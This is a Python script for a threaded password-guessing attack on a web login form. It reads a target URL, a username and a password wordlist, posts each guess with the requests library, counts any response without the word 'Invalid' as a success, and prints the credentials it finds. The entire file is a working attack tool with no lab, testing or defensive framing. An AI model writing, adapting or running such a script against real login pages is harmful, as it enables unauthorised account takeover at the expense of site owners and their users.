import os
import argparse
import requests
from bs4 import BeautifulSoup as bs
import concurrent.futures
from datetime import datetime as dt



parser = argparse.ArgumentParser(description='e.g. python3 %s -url http://example.com/ -user root -dict password.txt -threads 2' % (os.path.basename(__file__)))
parser.add_argument('-url', help='The URL of target website', required=True)
parser.add_argument('-user', help='username (default: root)', required=True)
parser.add_argument('-dict', help='The file path of password dictionary', required=True)
parser.add_argument('-threads', default=24, type=int, help='Threads (default: 24)')
args = parser.parse_args()
URL = args.url
USER = args.user
WORDLIST = args.dict
THREADS = args.threads


def req(passwd):
    with requests.Session() as s:
        r1 = s.get(URL)
        payload = {"username":USER,"password":passwd}
        res = s.post(URL, data=payload)
        if "Invalid" not in res.text:
            return True, f"{USER}:{passwd}"
        else:
            return False, False


def load_words(filename):
    with open(filename, "r", encoding="utf-8") as f:
        for line in f:
            yield line.strip()


def main():
    words = list(load_words(WORDLIST))
    count = len(words)
    times = []
    print(f"THREADS:{THREADS} | TOTAL WORDS: {count}")
    stt = dt.now()
    for st in range(0, count, THREADS):
        lim = st + THREADS
        if lim > count:
            lim = count
            batch = words[st:]
        else:
            batch = words[st:lim]
        tb = dt.now()
        with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
            results = executor.map(req, batch)
            for res in results:
                status, creds = res
                if status:
                    print(f"Login Successful! Creds: {creds}")
                    break
        times.append((dt.now() - tb).total_seconds())
        t_avg = sum(times) / len(times)
        est = t_avg * ((count-lim)/THREADS)
        print("                                                                                \r", end="")
        print(f"WORDS: {lim}/{count} | Avg TIME/Exec: {t_avg:.2f} | Est.Time: {est:.2f}s\r", end="")
    print("                                                                                \r", end="")
    print(f"Tried Words: {lim}/{count} | Time Taken: {(dt.now() - stt).total_seconds():.2f}s")



if __name__ == "__main__":
    main()